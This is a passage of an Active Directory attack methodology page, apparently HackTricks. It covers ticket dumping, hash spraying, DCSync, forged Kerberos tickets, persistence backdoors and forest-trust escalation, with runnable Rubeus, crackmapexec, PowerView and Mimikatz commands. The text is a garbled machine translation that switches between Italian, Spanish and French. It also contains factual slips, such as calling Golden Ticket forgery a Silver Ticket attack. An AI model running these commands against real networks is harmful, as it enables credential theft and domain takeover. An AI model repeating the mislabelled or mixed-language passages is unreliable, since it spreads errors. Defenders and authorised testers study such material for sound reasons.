Una copia leggibile di un blob `msDS-ManagedPassword` in un file, una condivisione o un backup costituisce una via di esposizione distinta: l'ACL di lettura LDAP non può proteggere una copia archiviata altrove. Verifica che i dati siano un blob di password gestita prima di interpretarli e distingui questa operazione sia da una lettura LDAP autorizzata sia dalla derivazione della chiave radice KDS.

### <span class="translation-source-anchor" id="kerberoast"></span>Kerberoasting

Il Kerberoasting consiste nell'ottenere **ticket TGS** utilizzati da servizi associati ad account utente e nel decifrarne la crittografia, basata sulle password degli utenti, **offline**.

Más información:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Conexión remota (RDP, SSH, FTP, Win-RM, etc.)

Una volta ottenute alcune credenziali, potresti verificare se hai accesso a qualche **macchina**. A tal fine, potresti usare **CrackMapExec** per tentare di connetterti a diversi server usando protocolli diversi, in base alle scansioni delle porte effettuate.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Escalation dei privilegi locali

Se hai compromesso delle credenziali o disponi di una sessione come utente normale del dominio e puoi accedere a **qualsiasi macchina del dominio**, cerca un modo per **escalare i privilegi localmente e raccogliere credenziali**. I privilegi di amministratore locale potrebbero consentirti di **estrarre gli hash di altri utenti** dalla memoria (LSASS) e dall'archiviazione locale (SAM).

C'è una pagina completa in questo libro sull'[**escalation locale dei privilegi in Windows**](../windows-local-privilege-escalation/index.html) e una [**lista di controllo**](../checklist-windows-privilege-escalation.md). Además, no olvides usar [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite).

### <span class="translation-source-anchor" id="current-session-tickets"></span>Tickets de la sesión actual

È molto **improbabile** che tu trovi **ticket** nell'utente corrente **che ti consentono di accedere** a risorse inattese, ma puoi verificare:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>Relay NTLM

Con credenziali di dominio o una sessione utente, riesamina gli [**attacchi di relay**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM: le tecniche di enumerazione autenticata e di coercizione possono rivelare percorsi di relay che non erano disponibili durante la ricognizione non autenticata.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Buscar credenciales en recursos compartidos de equipos | Recursos compartidos SMB

Ora che disponi di alcune credenziali di base, dovresti verificare se riesci a **trovare** **file interessanti condivisi all'interno di AD**. Potresti farlo manualmente, ma è un'attività molto noiosa e ripetitiva (e lo è ancora di più se trovi centinaia di documenti da controllare).

[**Segui questo link per scoprire gli strumenti che puoi usare.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>Robar credenciales NTLM

Se riesci ad **accedere ad altri PC o condivisioni** , potresti **posizionare file** (come un file SCF) che, se qualcuno vi accede, generer**anno un’autenticazione NTLM contro di te** , così potrai **rubare** la **sfida NTLM** per decifrarla:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Incubo della stampa

Questa vulnerabilità consentiva a qualsiasi utente autenticato di **compromettere il controller di dominio**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Escalation de privilèges sur Active Directory AVEC des identifiants/une session privilégiés

**Pour les techniques suivantes, un utilisateur de domaine standard ne suffit pas : vous avez besoin de privilèges ou d’identifiants particuliers pour mener ces attaques.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Extraction des hachages

Espérons que vous avez réussi à **compromettre un compte d’administrateur local** à l’aide de [AsRepRoast](asreproast.md), [pulvérisation de mots de passe](password-spraying.md), [Kerberoast](kerberoast.md), [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), y compris le relais, [EvilSSDP](../../generic-methodologies-and-resources/pentesting-network/spoofing-ssdp-and-upnp-devices.md), [l’escalade de privilèges localement](../windows-local-privilege-escalation/index.html).\
Ensuite, il est temps d’extraire tous les hachages de la mémoire et du système local.\
[**Lisez cette page sur les différentes façons d’obtenir les hachages.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Passa l’hash

**Une fois que vous disposez du hachage d’un utilisateur**, vous pouvez l’utiliser pour **usurper son identité** .\
Vous devez utiliser un **outil** qui va **effectuer** l’**authentification NTLM à l’aide** de ce **hachage**, **ou** créer une nouvelle **sessionlogon** et **injecter** ce **hachage** dans **LSASS**, afin que ce **hachage soit utilisé** lors de toute **authentification NTLM**. C’est ce que fait la dernière option de mimikatz.\
[**Lisez cette page pour en savoir plus.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Su Pass the Hash/Pass the Key

Cette attaque vise à **utiliser le hachage NTLM de l’utilisateur pour demander des tickets Kerberos**, en remplacement de la méthode courante Pass The Hash via le protocole NTLM. Elle peut donc s’avérer particulièrement **utile dans les réseaux où le protocole NTLM est désactivé** et où seul **Kerberos est autorisé** comme protocole d’authentification.


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Passa il biglietto

Dans la méthode d’attaque **Pass The Ticket (PTT)** , les attaquants **volent le ticket d’authentification d’un utilisateur** plutôt que son mot de passe ou ses valeurs de hachage. Ce ticket volé sert ensuite à **usurper l’identité de l’utilisateur**, ce qui permet d’accéder sans autorisation aux ressources et services d’un réseau.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Réutilisation des identifiants

Si vous disposez du **hachage** ou du **mot de passe** d’un **administrateur local**, vous devriez essayer de vous **connecter localement** à d’autres **PC** avec ces identifiants.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Notez que cette méthode est assez **bruyante** et que **LAPS** permettrait de l’**atténuer** .

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Abus de MSSQL et liens de confiance

Si un utilisateur dispose des privilèges nécessaires pour **accéder aux instances MSSQL**, il pourrait s’en servir pour **exécuter des commandes** sur l’hôte MSSQL (si le service s’exécute en tant que SA), **voler** le **hachage** NetNTLM, voire effectuer une **attaque** par **relais**.\
Si une instance MSSQL est considérée comme fiable par une autre instance via un lien de base de données, un utilisateur disposant de privilèges sur la base de données liée peut être en mesure d’**utiliser la relation de confiance pour exécuter des requêtes sur l’autre instance**. Questi trust possono essere concatenati e, alla fine, arrivare a un database configurato in modo errato, dove l'utente può eseguire comandi.\
**I collegamenti tra database funzionano anche attraverso i trust tra foreste.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Abuso delle piattaforme IT per la gestione e la distribuzione delle risorse

Le suite di terze parti per l'inventario e la distribuzione espongono spesso percorsi privilegiati per ottenere credenziali ed eseguire codice. Vedi:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Delega non vincolata

Se trovi un oggetto Computer con l'attributo [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) e disponi di privilegi di dominio sul computer, potrai estrarre dalla memoria i TGT di tutti gli utenti che accedono al computer.\
Quindi, se un **Amministratore di dominio accede al computer**, potrai estrarre il suo TGT e impersonarlo usando [Pass the Ticket](pass-the-ticket.md).\
Grazie alla delega vincolata, potresti persino **compromettere automaticamente un server di stampa** (si spera un controller di dominio).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Delega vincolata

Se a un utente o a un computer è consentita la «delega vincolata», potrà **impersonare qualsiasi utente per accedere a determinati servizi su un computer**.\
Quindi, se **comprometti l'hash** di questo utente/computer, potrai **impersonare qualsiasi utente** (anche gli amministratori di dominio) per accedere a determinati servizi.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Delega vincolata basata sulle risorse

Avere privilegi di **SCRITTURA** su un oggetto di Active Directory appartenente a un computer remoto consente di ottenere l'esecuzione di codice con **privilegi elevati**:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Abuso di autorizzazioni/ACL

L'utente compromesso potrebbe avere **privilegi interessanti su alcuni oggetti del dominio** , che potrebbero consentirti di **spostarti** lateralmente o di **escalare** i privilegi.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Abuso del servizio Spooler di stampa

Individuare un **servizio Spooler in ascolto** nel dominio può essere **sfruttato** per **ottenere nuove credenziali** ed **escalare i privilegi**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Abuso delle sessioni di terze parti

Se **altri utenti** **accedono** al computer **compromesso** , è possibile **recuperare le credenziali dalla memoria** e persino **iniettare beacon nei loro processi** per impersonarli.\
Di solito gli utenti accedono al sistema tramite RDP; ecco quindi come eseguire un paio di attacchi contro sessioni RDP di terze parti:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** offre un sistema per gestire la **password dell'amministratore locale** sui computer aggiunti al dominio, garantendo che sia **randomizzata**, univoca e **modificata** frequentemente. Queste password sono archiviate in Active Directory e l'accesso è controllato tramite ACL, in modo da consentirlo solo agli utenti autorizzati. Con autorizzazioni sufficienti per accedere a queste password, è possibile spostarsi lateralmente su altri computer.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Furto di certificati

Per informazioni sulla registrazione AD CS, la mappatura dei certificati e l'enumerazione prima di procedere con il furto di certificati o l'abuso dei modelli, consulta la [panoramica dei certificati AD](ad-certificates.md).

**Raccogliere i certificati** dalla macchina compromessa potrebbe essere un modo per aumentare i privilegi nell'ambiente:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Abuso dei modelli di certificato

Se sono configurati **modelli vulnerabili** , è possibile abusarne per aumentare i privilegi:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Post-sfruttamento con un account con privilegi elevati

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Estrazione delle credenziali di dominio

Una volta ottenuti i privilegi di **Amministratore di dominio** o, meglio ancora, di **Amministratore aziendale** , puoi **estrarre** il **database di dominio**: _ntds.dit_.

[**Puoi trovare qui ulteriori informazioni sull'attacco DCSync**](dcsync.md).

[**Puoi trovare qui ulteriori informazioni su come sottrarre il file NTDS.dit**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

Un archivio di backup leggibile contenente `ntds.dit` insieme all'hive `SYSTEM` va considerato materiale di directory esposto anche prima dell'estrazione. Un hash di password obsoleto non rende sicuri gli altri attributi dell'oggetto: campi come `description` possono contenere credenziali o note operative. Esamina prima i nomi dei file nell'archivio e tieni i contenuti del database estratti fuori dai normali risultati dell'enumerazione.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Aumento dei privilegi come persistenza

Alcune delle tecniche discusse in precedenza possono essere utilizzate per la persistenza.\
Ad esempio, potresti:

- Rendere gli utenti vulnerabili a [**Kerberoast**](kerberoast.md)

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Rendere gli utenti vulnerabili a [**ASREPRoast**](asreproast.md)

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Concedere a un utente i privilegi [**DCSync**](#dcsync)

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Ticket d’argento

L'**attacco Silver Ticket** crea un **ticket Ticket Granting Service (TGS) legittimo** per un servizio specifico utilizzando l'**hash NTLM** (ad esempio, l'**hash dell'account del PC**). Questo metodo viene utilizzato per **accedere ai privilegi del servizio**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Ticket d’oro

Un **attacco Golden Ticket** prevede che un aggressore ottenga l'accesso all'**hash NTLM dell'account krbtgt** in un ambiente Active Directory (AD). Questo account è speciale perché viene utilizzato per firmare tutti i **ticket Ticket Granting (TGT)**, essenziali per l'autenticazione nella rete AD.

Una volta ottenuto questo hash, l’attaccante può creare **TGT** per qualsiasi account scelga (attacco Silver Ticket).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Biglietto Diamond

Sono simili ai Golden Ticket, ma contraffatti in modo da **eludere i comuni meccanismi di rilevamento dei Golden Ticket.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Persistenza tramite certificati dell’account**

**Possedere i certificati di un account o poterli richiedere** è un ottimo modo per mantenere la persistenza nell’account dell’utente (anche se cambia la password):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Persistenza nel dominio tramite certificati**

**È possibile usare i certificati anche per mantenere privilegi elevati all’interno del dominio:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>Gruppo AdminSDHolder

L’oggetto **AdminSDHolder** in Active Directory garantisce la sicurezza dei **gruppi privilegiati** (come Domain Admins ed Enterprise Admins) applicando a tutti questi gruppi un **elenco di controllo degli accessi (ACL)** standard, per impedire modifiche non autorizzate. Tuttavia, questa funzionalità può essere sfruttata: se un attaccante modifica l’ACL di AdminSDHolder per concedere l’accesso completo a un utente standard, quest’ultimo ottiene un ampio controllo su tutti i gruppi privilegiati. Questa misura di sicurezza, pensata per proteggere, può quindi rivelarsi controproducente e consentire accessi non autorizzati se non viene monitorata attentamente.

[**Ulteriori informazioni sul gruppo AdminDSHolder sono disponibili qui.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>Credenziali DSRM

Su ogni **controller di dominio (DC)** è presente un account **amministratore locale** . Ottenendo i privilegi di amministratore su una macchina del genere, è possibile estrarre l’hash dell’amministratore locale usando **mimikatz**. Successivamente, è necessario modificare il registro per **abilitare l’uso di questa password**, consentendo l’accesso remoto all’account di amministratore locale.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>Persistenza tramite ACL

È possibile **concedere** a un **utente** **autorizzazioni speciali** su specifici oggetti del dominio, consentendogli di **elevare i privilegi in futuro**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Descrittori di sicurezza

I **descrittori di sicurezza** vengono usati per **memorizzare** le **autorizzazioni** che un **oggetto** ha **su** un **oggetto**. È sufficiente **apportare** una **piccola modifica** al **descrittore di sicurezza** di un oggetto per ottenere privilegi molto interessanti su di esso, senza dover appartenere a un gruppo privilegiato.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Oggetti dinamici: antianalisi forense ed elusione

Sfruttare la classe ausiliaria `dynamicObject` per creare entità principali/GPO/record DNS di breve durata con `entryTTL`/`msDS-Entry-Time-To-Die`; si eliminano automaticamente senza lasciare tombstone, cancellando le tracce LDAP ma lasciando SID orfani, riferimenti `gPLink` non validi o risposte DNS memorizzate nella cache (ad es. contaminazione degli ACE di AdminSDHolder o reindirizzamenti DNS integrati in AD tramite `gPCFileSysPath` dannosi).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>Chiave scheletro

Modifica **LSASS** in memoria per stabilire una **password universale**, ottenendo l'accesso a tutti gli account del dominio.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>SSP personalizzato

[Scopri qui cos'è un SSP (Security Support Provider).](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Puoi creare un **SSP personalizzato** per **catturare** in **testo in chiaro** le **credenziali** utilizzate per accedere alla macchina.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Registra un **nuovo controller di dominio** in AD e lo utilizza per **inviare attributi** (SIDHistory, SPN...) agli oggetti specificati, **senza** lasciare alcun **log** relativo alle **modifiche**. Sono necessari privilegi da **DA** e bisogna trovarsi nel **dominio radice**.\
Nota: se utilizzi dati errati, verranno generati log piuttosto compromettenti.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>Persistenza LAPS

In precedenza abbiamo visto come elevare i privilegi se si dispone di **permessi sufficienti per leggere le password LAPS**. Tuttavia, queste password possono essere utilizzate anche per **mantenere la persistenza**.\
Controlla:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Escalation dei privilegi nella foresta - Trust di dominio

Microsoft considera la **foresta** il perimetro di sicurezza. Ciò implica che **la compromissione di un singolo dominio potrebbe potenzialmente portare alla compromissione dell'intera foresta**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Un [**trust di dominio**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) è un meccanismo di sicurezza che consente a un utente di un **dominio** di accedere alle risorse di un altro **dominio**. In sostanza, crea un collegamento tra i sistemi di autenticazione dei due domini, consentendo alle verifiche di autenticazione di avvenire senza interruzioni. Quando i domini configurano un trust, si scambiano e conservano specifiche **chiavi** nei rispettivi **controller di dominio (DC)**, fondamentali per l'integrità del trust.

In uno scenario tipico, se un utente desidera accedere a un servizio in un **dominio trusted**, deve prima richiedere al DC del proprio dominio un ticket speciale, chiamato **TGT inter-realm** . Questo TGT è crittografato con una **chiave** condivisa concordata da entrambi i domini. L'utente presenta quindi questo TGT al **DC del dominio trusted** per ottenere un ticket di servizio (**TGS**). Dopo che il DC del dominio trusted ha convalidato correttamente il TGT inter-realm, emette un TGS, concedendo all'utente l'accesso al servizio.

**Passaggi**:

1. Un **computer client** nel **dominio 1** avvia il processo utilizzando il proprio **hash NTLM** per richiedere un **Ticket Granting Ticket (TGT)** al proprio **controller di dominio (DC1)**.
2. Se il client viene autenticato correttamente, DC1 emette un nuovo TGT.
3. Il client richiede quindi a DC1 un **TGT inter-realm** , necessario per accedere alle risorse di **Domain 2**.
4. Il TGT inter-realm è crittografato con una **chiave di trust** condivisa tra DC1 e DC2 nell'ambito della trust bidirezionale tra i due domini.
5. Il client presenta il TGT inter-realm al **controller di dominio di Domain 2 (DC2)**.
6. DC2 verifica il TGT inter-realm usando la chiave di trust condivisa e, se è valido, rilascia un **Ticket Granting Service (TGS)** per il server in Domain 2 a cui il client vuole accedere.
7. Infine, il client presenta questo TGS al server, crittografato con l'hash dell'account del server, per ottenere l'accesso al servizio in Domain 2.

### <span class="translation-source-anchor" id="different-trusts"></span>Diversi tipi di trust

È importante notare che **una trust può essere unidirezionale o bidirezionale**. Nel caso delle trust bidirezionali, entrambi i domini si fidano l'uno dell'altro; nella relazione di trust **unidirezionale** , invece, uno dei domini è quello **considerato affidabile** e l'altro quello **che concede la fiducia** . In quest'ultimo caso, **sarà possibile accedere alle risorse del dominio che concede la fiducia solo dal dominio considerato affidabile**.

Se Domain A si fida di Domain B, A è il dominio che concede la fiducia e B quello considerato affidabile. Inoltre, in **Domain A** si tratta di una trust **in uscita**, mentre in **Domain B** si tratta di una trust **in entrata**.

**Relazioni di trust diverse**

- **Trust padre-figlio**: è una configurazione comune all'interno della stessa foresta, in cui un dominio figlio dispone automaticamente di una trust transitiva bidirezionale con il dominio padre. In sostanza, le richieste di autenticazione possono fluire senza interruzioni tra il padre e il figlio.
- **Trust di collegamento incrociato**: dette anche «trust shortcut», vengono stabilite tra domini figlio per accelerare i processi di referral. Nelle foreste complesse, i referral di autenticazione devono in genere risalire fino alla radice della foresta e poi scendere fino al dominio di destinazione. La creazione di collegamenti incrociati accorcia il percorso, con vantaggi particolarmente significativi negli ambienti distribuiti su vaste aree geografiche.
- **Trust esterne**: vengono configurate tra domini diversi e non correlati e sono, per natura, non transitive. Secondo la [documentazione Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>), le trust esterne sono utili per accedere alle risorse di un dominio esterno alla foresta corrente, non connesso tramite una trust tra foreste. Le trust esterne rafforzano la sicurezza tramite il filtraggio dei SID.
- **Trust radice di albero**: vengono stabilite automaticamente tra il dominio radice della foresta e una nuova radice di albero aggiunta. Anche se non sono molto comuni, le trust radice di albero sono importanti per aggiungere nuove strutture di domini a una foresta, consentendo loro di mantenere un nome di dominio univoco e garantendo la transitività bidirezionale. Per ulteriori informazioni, consulta la [guida Microsoft](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>).
- **Trust tra foreste**: questo tipo di trust è bidirezionale e transitiva tra le radici di due foreste e applica inoltre il filtraggio dei SID per rafforzare la sicurezza.
- **Trust MIT**: queste trust vengono stabilite con domini Kerberos non Windows conformi a [RFC4120](https://tools.ietf.org/html/rfc4120). Sono un po' più specialistiche e pensate per ambienti che richiedono l'integrazione con sistemi basati su Kerberos al di fuori dell'ecosistema Windows.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>Altre differenze nelle **relazioni di trust**

- Una relazione di trust può anche essere **transitiva** (A si fida di B, B si fida di C, quindi A si fida di C) oppure **non transitiva**.
- Una relazione di trust può essere configurata come **trust bidirezionale** (ciascuno si fida dell’altro) oppure come **trust unidirezionale** (solo uno dei due si fida dell’altro).

### <span class="translation-source-anchor" id="attack-path"></span>Percorso di attacco

1. **Enumerare** le relazioni di trust
2. Verifica se qualche **entità di sicurezza** (utente/gruppo/computer) ha **accesso** alle risorse dell’**altro dominio**, magari tramite voci ACE o perché appartiene a gruppi dell’altro dominio. Cerca **relazioni tra domini** (probabilmente il trust è stato creato proprio per questo).
   1. In questo caso, il Kerberoasting potrebbe essere un’altra opzione.
3. **Comprometti** gli **account** che possono **spostarsi lateralmente** tra i domini.

Gli aggressori possono accedere alle risorse di un altro dominio tramite tre meccanismi principali:

- **Appartenenza a gruppi locali**: le entità possono essere aggiunte a gruppi locali sui computer, come il gruppo “Administrators” su un server, ottenendo così un controllo significativo su quel computer.
- **Appartenenza a gruppi del dominio esterno**: le entità possono anche far parte di gruppi all’interno del dominio esterno. Tuttavia, l’efficacia di questo metodo dipende dal tipo di trust e dall’ambito del gruppo.
- **Elenco di controllo degli accessi (ACL)**: le entità possono essere specificate in un’**ACL**, in particolare come entità nelle **ACE** all’interno di una **DACL**, ottenendo l’accesso a risorse specifiche. Per chi desidera approfondire il funzionamento di ACL, DACL e ACE, il white paper intitolato “[An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)” è una risorsa preziosa.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>Individuare utenti/gruppi esterni con autorizzazioni

Puoi controllare **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** per trovare entità di sicurezza esterne nel dominio. Si tratta di utenti/gruppi di **un dominio/una foresta esterni**.

Puoi verificarlo in **Bloodhound** oppure usando PowerView:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Escalation dei privilegi da figlio a padre nella foresta

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Altri modi per enumerare i trust di dominio:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Esistono **2 chiavi di trust**, una per _Child --> Parent_ e un’altra per _Parent_ --> _Child_.\
> Puoi ottenere quella usata dal dominio corrente con:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>Iniezione della cronologia dei SID

Esegui un’escalation dei privilegi fino a Enterprise Admin nel dominio figlio/padre sfruttando il trust tramite l’iniezione della cronologia dei SID:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Sfruttare una Configuration NC scrivibile

È fondamentale capire come sfruttare il contesto dei nomi di configurazione (NC). Negli ambienti Active Directory (AD), la Configuration NC funge da archivio centrale dei dati di configurazione dell’intera foresta. Questi dati vengono replicati a ogni controller di dominio (DC) all’interno della foresta; i DC scrivibili mantengono una copia scrivibile della Configuration NC. Per sfruttare questa situazione, è necessario disporre dei **privilegi SYSTEM su un DC**, preferibilmente un DC figlio.

**Collegare una GPO al sito del DC radice**

Il contenitore Sites della Configuration NC include informazioni sui siti di tutti i computer aggiunti al dominio nella foresta AD. Operando con privilegi SYSTEM su un qualsiasi DC, gli aggressori possono collegare GPO ai siti del DC radice. Questa azione può compromettere il dominio radice manipolando i criteri applicati a tali siti.

Per informazioni approfondite, è possibile consultare la ricerca su [Bypassing SID Filtering](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4).<sup>[[12]](#references)</sup>

**Compromettere qualsiasi gMSA nella foresta**

Un vettore di attacco consiste nel prendere di mira le gMSA con privilegi nel dominio. La chiave radice KDS, essenziale per calcolare le password delle gMSA, è archiviata nella Configuration NC. Con privilegi SYSTEM su un qualsiasi DC, è possibile accedere alla chiave radice KDS e calcolare le password di qualsiasi gMSA nella foresta.

Un’analisi dettagliata e una guida passo passo sono disponibili in:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Attacco complementare alle MSA delegate (BadSuccessor – abuso degli attributi di migrazione):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Ulteriore ricerca esterna: [Golden gMSA Trust Attacks](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Attacco tramite modifica dello schema**

Questo metodo richiede pazienza, in attesa che vengano creati nuovi oggetti AD con privilegi. Con privilegi SYSTEM, un aggressore può modificare lo schema AD per concedere a qualsiasi utente il controllo completo su tutte le classi. Ciò potrebbe consentire l’accesso non autorizzato e il controllo sui nuovi oggetti AD creati.

Ulteriori approfondimenti sono disponibili in [Schema Change Trust Attacks](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6).<sup>[[14]](#references)</sup>

**Da DA a EA con ADCS ESC5**

La vulnerabilità ADCS ESC5 prende di mira il controllo degli oggetti dell’infrastruttura a chiave pubblica (PKI) per creare un modello di certificato che consenta l’autenticazione come qualsiasi utente della foresta. Poiché gli oggetti PKI risiedono nella Configuration NC, compromettere un DC figlio scrivibile permette di eseguire attacchi ESC5.

Ulteriori dettagli sono disponibili in [From DA to EA with ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/).<sup>[[15]](#references)</sup> Negli scenari in cui ADCS non è presente, l’aggressore può configurare i componenti necessari, come descritto in [Escalating from Child Domain Admins to Enterprise Admins](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Dominio di una foresta esterna: unidirezionale (in entrata) o bidirezionale

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

In questo scenario, **il tuo dominio è considerato attendibile** da un dominio esterno, che ti concede **autorizzazioni non determinate** su di esso. Dovrai individuare **quali entità del tuo dominio dispongono di quale livello di accesso sul dominio esterno** e poi provare a sfruttarlo:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

